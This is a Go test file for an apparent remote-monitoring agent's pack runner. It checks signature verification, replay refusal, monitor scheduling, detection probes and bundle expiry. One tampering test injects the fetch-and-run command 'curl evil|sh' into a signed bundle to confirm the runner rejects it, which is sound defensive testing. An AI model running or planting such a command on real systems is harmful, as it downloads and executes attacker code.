package packrun

import (
	"context"
	"errors"
	"io"
	"log/slog"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/codex666-cenotaph/rmmagic/agent/internal/discovery"
	agentexec "github.com/codex666-cenotaph/rmmagic/agent/internal/exec"
	"github.com/codex666-cenotaph/rmmagic/shared/hybridsig"
	"github.com/codex666-cenotaph/rmmagic/shared/packbundle"
)

const devID = "11111111-1111-1111-1111-111111111111"

// fakeExec records runs per script body and checks they never overlap.
type fakeExec struct {
	mu       sync.Mutex
	dur      time.Duration
	runs     map[string][]span
	active   map[string]int
	total    int
	maxTotal int
	overlap  bool
	cancels  int
}

type span struct{ start, end time.Time }

func newFakeExec(d time.Duration) *fakeExec {
	return &fakeExec{dur: d, runs: map[string][]span{}, active: map[string]int{}}
}

func (f *fakeExec) run(ctx context.Context, o agentexec.Options) agentexec.Result {
	body := o.Spec.Body
	f.mu.Lock()
	f.active[body]++
	f.total++
	if f.active[body] > 1 {
		f.overlap = true
	}
	f.maxTotal = max(f.maxTotal, f.total)
	f.mu.Unlock()
	start := time.Now()
	var err error
	select {
	case <-time.After(f.dur):
	case <-ctx.Done():
		err = ctx.Err()
	}
	end := time.Now()
	f.mu.Lock()
	f.active[body]--
	f.total--
	if err != nil {
		f.cancels++
	}
	f.runs[body] = append(f.runs[body], span{start, end})
	f.mu.Unlock()
	return agentexec.Result{Output: []byte(`{"values":{"n":1}}`), StartedAt: start, FinishedAt: end, Err: err}
}

func (f *fakeExec) count(body string) int {
	f.mu.Lock()
	defer f.mu.Unlock()
	return len(f.runs[body])
}

type fakeSink struct {
	mu   sync.Mutex
	dets []DetectionReport
	mons []MonitorReport
}

func (s *fakeSink) Detections(_ string, r []DetectionReport) {
	s.mu.Lock()
	s.dets = append(s.dets, r...)
	s.mu.Unlock()
}

func (s *fakeSink) Monitor(r MonitorReport) {
	s.mu.Lock()
	s.mons = append(s.mons, r)
	s.mu.Unlock()
}

func (s *fakeSink) monitors() []MonitorReport {
	s.mu.Lock()
	defer s.mu.Unlock()
	return append([]MonitorReport(nil), s.mons...)
}

type harness struct {
	t      *testing.T
	pub    *hybridsig.PublicKey
	priv   *hybridsig.PrivateKey
	marker string // the file the pack detects
	exec   *fakeExec
	sink   *fakeSink
	r      *Runner
	issued time.Time
}

func newHarness(t *testing.T, stateDir string) *harness {
	priv, _ := hybridsig.GenerateKey()
	pub := priv.Public()
	h := &harness{t: t, pub: pub, priv: priv, marker: filepath.Join(t.TempDir(), "app.conf"),
		exec: newFakeExec(50 * time.Millisecond), sink: &fakeSink{}, issued: time.Now().Add(-time.Minute)}
	if err := os.WriteFile(h.marker, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	h.r = h.runner(stateDir)
	return h
}

func (h *harness) runner(stateDir string) *Runner {
	r := &Runner{Log: slog.New(slog.NewTextHandler(io.Discard, nil)), StateDir: stateDir, DeviceID: devID,
		PinnedKey: func() *hybridsig.PublicKey { return h.pub }, Env: discovery.DefaultEnv(),
		Exec: h.exec.run, Sink: h.sink, MaxConcurrent: 2, unit: 10 * time.Millisecond, detectEvery: time.Hour}
	return r
}

func (h *harness) pack(id string, monitors ...string) packbundle.Pack {
	pk := packbundle.Pack{PackID: id, Name: id, Version: "1.0.0", Digest: strings.Repeat("a", 64),
		Probes: []packbundle.Probe{{Index: 0, Type: packbundle.ProbeFile, Path: h.marker}}}
	for _, m := range monitors {
		pk.Monitors = append(pk.Monitors, packbundle.Monitor{MonitorID: m, IntervalS: 60, TimeoutS: 30,
			Script: packbundle.Script{Language: "bash", Body: id + "/" + m}})
	}
	return pk
}

// bundle signs a bundle issued later than the previous one.
func (h *harness) bundle(packs ...packbundle.Pack) packbundle.Envelope {
	h.issued = h.issued.Add(time.Second)
	env, err := packbundle.Sign(h.priv, packbundle.Payload{Format: packbundle.FormatVersion, DeviceID: devID,
		IssuedAtMs: h.issued.UnixMilli(), ExpiresAtMs: h.issued.Add(packbundle.Validity).UnixMilli(), Packs: packs})
	if err != nil {
		h.t.Fatal(err)
	}
	return env
}

func (h *harness) start() context.CancelFunc {
	ctx, cancel := context.WithCancel(context.Background())
	go h.r.Run(ctx)
	h.t.Cleanup(cancel)
	return cancel
}

func waitFor(t *testing.T, what string, d time.Duration, ok func() bool) {
	t.Helper()
	deadline := time.Now().Add(d)
	for !ok() {
		if time.Now().After(deadline) {
			t.Fatalf("timed out waiting for %s", what)
		}
		time.Sleep(10 * time.Millisecond)
	}
}

func TestAcceptVerifyPersistReload(t *testing.T) {
	dir := t.TempDir()
	h := newHarness(t, dir)
	good := h.bundle(h.pack("acme.app", "queue"))
	if err := h.r.Accept(good); err != nil {
		t.Fatalf("valid bundle refused: %v", err)
	}
	if _, _, st := h.r.Status(); len(st) != 1 || st[0].PackID != "acme.app" {
		t.Fatalf("status: %+v", st)
	}
	if runtime.GOOS != "windows" {
		fi, err := os.Stat(filepath.Join(dir, BundleFile))
		if err != nil || fi.Mode().Perm() != 0o600 {
			t.Fatalf("stored bundle: %v %v", fi, err)
		}
	}

	// Refused bundles change nothing: the last valid one stays.
	otherPriv, _ := hybridsig.GenerateKey()
	forged, _ := packbundle.Sign(otherPriv, packbundle.Payload{Format: 1, DeviceID: devID,
		IssuedAtMs: h.issued.Add(time.Hour).UnixMilli(), ExpiresAtMs: h.issued.Add(2 * time.Hour).UnixMilli()})
	tampered := h.bundle(h.pack("acme.app", "queue"))
	tampered.Payload = []byte(strings.Replace(string(tampered.Payload), "acme.app/queue", "curl evil|sh", 1))
	for name, env := range map[string]packbundle.Envelope{
		"replay":   good,
		"forged":   forged,
		"tampered": tampered,
		"unsigned": {Payload: good.Payload},
	} {
		if err := h.r.Accept(env); err == nil {
			t.Errorf("%s bundle accepted", name)
		}
	}
	if _, _, st := h.r.Status(); len(st) != 1 || st[0].Monitors[0].MonitorID != "queue" {
		t.Fatalf("refused bundle changed the running one: %+v", st)
	}

	// A restart restores the stored bundle, and still refuses the replay.
	r2 := h.runner(dir)
	if err := r2.Load(); err != nil {
		t.Fatalf("reload: %v", err)
	}
	if _, _, st := r2.Status(); len(st) != 1 {
		t.Fatalf("reloaded status: %+v", st)
	}
	if err := r2.Accept(good); !errors.Is(err, packbundle.ErrReplay) {
		t.Fatalf("replay after restart: %v", err)
	}

	// Without a pinned key nothing is accepted or restored.
	r3 := h.runner(dir)
	r3.PinnedKey = func() *hybridsig.PublicKey { return nil }
	if err := r3.Load(); err == nil {
		t.Fatal("stored bundle restored without a pinned key")
	}
	if err := r3.Accept(h.bundle(h.pack("acme.app"))); !errors.Is(err, packbundle.ErrNoKey) {
		t.Fatalf("accept without key: %v", err)
	}
	// A stored bundle edited on disk does not verify.
	raw, _ := os.ReadFile(filepath.Join(dir, BundleFile))
	_ = os.WriteFile(filepath.Join(dir, BundleFile), []byte(strings.Replace(string(raw), `"signature":"`, `"signature":"AA`, 1)), 0o600)
	if err := h.runner(dir).Load(); err == nil {
		t.Fatal("edited stored bundle restored")
	}
}

// Monitors run on their interval, never overlap, respect the shared
// concurrency bound, and report raw results.
func TestSchedulerIntervalNoOverlap(t *testing.T) {
	h := newHarness(t, "")
	h.exec.dur = 150 * time.Millisecond
	if err := h.r.Accept(h.bundle(h.pack("acme.app", "a", "b", "c", "d"))); err != nil {
		t.Fatal(err)
	}
	h.start()
	waitFor(t, "three runs of each monitor", 10*time.Second, func() bool {
		for _, m := range []string{"a", "b", "c", "d"} {
			if h.exec.count("acme.app/"+m) < 3 {
				return false
			}
		}
		return true
	})
	h.exec.mu.Lock()
	defer h.exec.mu.Unlock()
	if h.exec.overlap {
		t.Error("two runs of one monitor overlapped")
	}
	if h.exec.maxTotal > 2 {
		t.Errorf("%d scripts ran at once, limit 2", h.exec.maxTotal)
	}
	interval := 60 * 10 * time.Millisecond
	for body, spans := range h.exec.runs {
		for i := 1; i < len(spans); i++ {
			// Next start is at least interval after the previous run ended.
			if gap := spans[i].start.Sub(spans[i-1].end); gap < interval-5*time.Millisecond {
				t.Errorf("%s: runs %d and %d only %s apart (interval %s)", body, i-1, i, gap, interval)
			}
		}
	}
	reps := h.sink.monitors()
	if len(reps) == 0 || reps[0].ExitCode == nil || *reps[0].ExitCode != 0 || reps[0].Stdout != `{"values":{"n":1}}` {
		t.Fatalf("reports: %+v", reps)
	}
	if len(h.sink.dets) == 0 || h.sink.dets[0].State != "positive" || h.sink.dets[0].Index != 0 {
		t.Fatalf("detections: %+v", h.sink.dets)
	}
}

// Detection turning negative stops the pack's monitors (a running one is
// cancelled and not reported); positive again resumes them, still no
// sooner than the interval after the last start.
func TestStopOnDetectionNegative(t *testing.T) {
	h := newHarness(t, "")
	h.exec.dur = 2 * time.Second // long run: it is running when detection flips
	if err := h.r.Accept(h.bundle(h.pack("acme.app", "q"))); err != nil {
		t.Fatal(err)
	}
	h.start()
	waitFor(t, "a run to start", 5*time.Second, func() bool {
		h.exec.mu.Lock()
		defer h.exec.mu.Unlock()
		return h.exec.active["acme.app/q"] == 1
	})
	if err := os.Remove(h.marker); err != nil {
		t.Fatal(err)
	}
	h.r.Wake()
	waitFor(t, "the run to be cancelled", 5*time.Second, func() bool {
		h.exec.mu.Lock()
		defer h.exec.mu.Unlock()
		return h.exec.cancels == 1
	})
	if n := len(h.sink.monitors()); n != 0 {
		t.Fatalf("cancelled run reported (%d)", n)
	}
	before := h.exec.count("acme.app/q")
	time.Sleep(1500 * time.Millisecond)
	if n := h.exec.count("acme.app/q"); n != before {
		t.Fatalf("monitor ran while detection was negative (%d -> %d)", before, n)
	}
	if _, _, st := h.r.Status(); st[0].Detection != "negative" || st[0].Monitors[0].Running {
		t.Fatalf("status: %+v", st[0])
	}
	if h.sink.dets[len(h.sink.dets)-1].State != "negative" || !strings.Contains(h.sink.dets[len(h.sink.dets)-1].Reason, "no file") {
		t.Fatalf("negative detection not reported: %+v", h.sink.dets)
	}

	// Positive again: the monitor resumes, no sooner than the interval
	// after the cancelled run started.
	h.exec.mu.Lock()
	h.exec.dur = 10 * time.Millisecond
	lastStart := h.exec.runs["acme.app/q"][len(h.exec.runs["acme.app/q"])-1].start
	h.exec.mu.Unlock()
	if err := os.WriteFile(h.marker, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	h.r.Wake()
	waitFor(t, "the monitor to resume", 5*time.Second, func() bool { return h.exec.count("acme.app/q") > before })
	h.exec.mu.Lock()
	resumed := h.exec.runs["acme.app/q"][before].start
	h.exec.mu.Unlock()
	if gap := resumed.Sub(lastStart); gap < 600*time.Millisecond-5*time.Millisecond {
		t.Fatalf("resumed %s after the last start, interval 600ms", gap)
	}
}

// A pack the server no longer delivers stops at once; an expired bundle
// stops everything.
func TestDropOnUndeliveryAndExpiry(t *testing.T) {
	h := newHarness(t, "")
	if err := h.r.Accept(h.bundle(h.pack("acme.app", "q"), h.pack("acme.other", "r"))); err != nil {
		t.Fatal(err)
	}
	h.start()
	waitFor(t, "both monitors to run", 5*time.Second, func() bool {
		return h.exec.count("acme.app/q") > 0 && h.exec.count("acme.other/r") > 0
	})
	if err := h.r.Accept(h.bundle(h.pack("acme.other", "r"))); err != nil {
		t.Fatal(err)
	}
	n := h.exec.count("acme.app/q")
	waitFor(t, "acme.other to run again", 5*time.Second, func() bool { return h.exec.count("acme.other/r") >= 2 })
	if h.exec.count("acme.app/q") != n {
		t.Fatal("undelivered pack kept running")
	}
	if _, _, st := h.r.Status(); len(st) != 1 || st[0].PackID != "acme.other" {
		t.Fatalf("status after undelivery: %+v", st)
	}

	// Expiry: a bundle valid for a moment only.
	h.issued = h.issued.Add(time.Second)
	env, _ := packbundle.Sign(h.priv, packbundle.Payload{Format: 1, DeviceID: devID,
		IssuedAtMs: h.issued.UnixMilli(), ExpiresAtMs: time.Now().Add(300 * time.Millisecond).UnixMilli(),
		Packs: []packbundle.Pack{h.pack("acme.other", "r")}})
	if err := h.r.Accept(env); err != nil {
		t.Fatal(err)
	}
	time.Sleep(400 * time.Millisecond)
	h.r.Detect(context.Background())
	if _, _, st := h.r.Status(); len(st) != 0 {
		t.Fatalf("expired bundle still running: %+v", st)
	}
}

func TestCombine(t *testing.T) {
	probes := []packbundle.Probe{{Index: 0}, {Index: 1}}
	res := func(a, b discovery.Outcome) map[int]discovery.ProbeResult {
		return map[int]discovery.ProbeResult{0: {Outcome: a}, 1: {Outcome: b}}
	}
	P, N, U := discovery.Positive, discovery.Negative, discovery.Unknown
	for _, c := range []struct {
		match string
		a, b  discovery.Outcome
		want  discovery.Outcome
	}{
		{"any", P, N, P}, {"any", N, U, U}, {"any", N, N, N}, {"", U, P, P},
		{"all", P, N, N}, {"all", P, U, U}, {"all", P, P, P}, {"all", U, N, N},
	} {
		if got := Combine(c.match, probes, res(c.a, c.b)); got != c.want {
			t.Errorf("%s(%v,%v) = %v, want %v", c.match, c.a, c.b, got, c.want)
		}
	}
}

func TestLocalManifestAndCheckOutput(t *testing.T) {
	raw := []byte(`{"format_version":1,"id":"acme.q","name":"Q","version":"1.0.0","kind":"app","parent":"os",
	 "detection":{"probes":[{"type":"always"}]},
	 "monitors":[{"id":"depth","source":"script","interval_s":60,"timeout_s":10,"instances":{"label":"Queue"},
	   "values":[{"name":"depth","type":"number"},{"name":"state","type":"string"}],
	   "scripts":[{"os":"linux","language":"bash","body":"echo"},{"os":"windows","language":"powershell","body":"echo"},
	              {"os":"darwin","language":"bash","body":"echo"}]}],
	 "rules":[]}`)
	pk, decl, err := PackFromManifest(raw, runtime.GOOS)
	if err != nil || len(pk.Monitors) != 1 {
		t.Fatalf("manifest: %v %+v", err, pk)
	}
	zero := 0
	ok := MonitorReport{ExitCode: &zero, Stdout: `{"instances":[{"name":"a","values":{"depth":3,"state":"ok"}}]}`}
	if err := CheckOutput(ok, decl["depth"]); err != nil {
		t.Fatalf("valid output: %v", err)
	}
	for name, out := range map[string]string{
		"undeclared": `{"values":{"other":1}}`, "type": `{"values":{"depth":"3"}}`,
		"not json": `depth=3`, "two": `{} {}`, "dup": `{"instances":[{"name":"a"},{"name":"a"}]}`,
	} {
		rep := ok
		rep.Stdout = out
		if CheckOutput(rep, decl["depth"]) == nil {
			t.Errorf("%s: accepted", name)
		}
	}
	one := 1
	if CheckOutput(MonitorReport{ExitCode: &one, Stdout: "{}"}, decl["depth"]) == nil {
		t.Error("non-zero exit accepted")
	}
}

// Back from being away (reconnect, resume from sleep): a monitor whose
// interval has passed by the wall clock runs once soon, one that is not
// due keeps its schedule, and missed runs are not caught up.
func TestResumeRunsDueMonitorsOnce(t *testing.T) {
	h := newHarness(t, "")
	var mu sync.Mutex
	var offset time.Duration
	h.r.Now = func() time.Time {
		mu.Lock()
		defer mu.Unlock()
		return time.Now().Add(offset)
	}
	pk := h.pack("acme.app")
	// interval 3600 test units = 36 s: no second run on its own here.
	pk.Monitors = []packbundle.Monitor{{MonitorID: "slow", IntervalS: 3600, TimeoutS: 30,
		Script: packbundle.Script{Language: "bash", Body: "acme.app/slow"}}}
	if err := h.r.Accept(h.bundle(pk)); err != nil {
		t.Fatal(err)
	}
	h.start()
	waitFor(t, "the first run", 5*time.Second, func() bool { return h.exec.count("acme.app/slow") == 1 })
	// Not due: a resume changes nothing.
	h.r.Resume()
	time.Sleep(600 * time.Millisecond)
	if n := h.exec.count("acme.app/slow"); n != 1 {
		t.Fatalf("a monitor that was not due ran on resume (%d runs)", n)
	}
	// The machine slept for two hours: the wall clock jumped, the
	// monotonic timers did not. Resume: one run soon, no catch-up.
	mu.Lock()
	offset = 2 * time.Hour
	mu.Unlock()
	h.r.Resume()
	waitFor(t, "the run after resume", 2*time.Second, func() bool { return h.exec.count("acme.app/slow") == 2 })
	h.r.Resume() // just ran: not due again
	time.Sleep(700 * time.Millisecond)
	if n := h.exec.count("acme.app/slow"); n != 2 {
		t.Fatalf("missed runs were caught up or the monitor re-ran: %d runs", n)
	}
}

// Tag probes (automatic tags) are run and reported, but never combined
// with the detection: a pack delivered only for its tags starts nothing,
// and a negative tag probe does not stop a positive detection.
func TestTagProbesReportedNotCombined(t *testing.T) {
	h := newHarness(t, "")
	pk := h.pack("acme.app", "mon")
	pk.TagProbes = []packbundle.Probe{{Index: 100, Type: packbundle.ProbeFile, Path: h.marker + ".missing"},
		{Index: 101, Type: packbundle.ProbeFile, Path: h.marker}}
	tagOnly := packbundle.Pack{PackID: "acme.tags", Name: "t", Version: "1.0.0", Digest: strings.Repeat("b", 64),
		Probes:    []packbundle.Probe{{Index: 0, Type: packbundle.ProbeAlways}},
		TagProbes: []packbundle.Probe{{Index: 120, Type: packbundle.ProbeFile, Path: h.marker}}}
	if err := h.r.Accept(h.bundle(pk, tagOnly)); err != nil {
		t.Fatal(err)
	}
	out := h.r.Detect(context.Background())
	if out["acme.app"] != discovery.Positive || out["acme.tags"] != discovery.Positive {
		t.Fatalf("detection: %v", out)
	}
	got := map[string]string{}
	h.sink.mu.Lock()
	for _, d := range h.sink.dets {
		got[d.PackID+"#"+strconvItoa(d.Index)] = d.State
	}
	h.sink.mu.Unlock()
	want := map[string]string{"acme.app#0": "positive", "acme.app#100": "negative", "acme.app#101": "positive", "acme.tags#120": "positive"}
	for k, v := range want {
		if got[k] != v {
			t.Errorf("%s: %q, want %q (all: %v)", k, got[k], v, got)
		}
	}
	if _, _, st := h.r.Status(); len(st) != 2 || len(st[1].Probes) != 2 || !st[1].Probes[1].Tag {
		t.Fatalf("status: %+v", st)
	}
	// The tag-only pack has no monitors: nothing runs for it.
	h.start()
	waitFor(t, "the assigned pack's monitor", 5*time.Second, func() bool { return h.exec.count("acme.app/mon") >= 1 })
	h.exec.mu.Lock()
	defer h.exec.mu.Unlock()
	for body := range h.exec.runs {
		if strings.HasPrefix(body, "acme.tags") {
			t.Fatalf("a probe-only pack ran %s", body)
		}
	}
}

func strconvItoa(i int) string { return strconv.Itoa(i) }
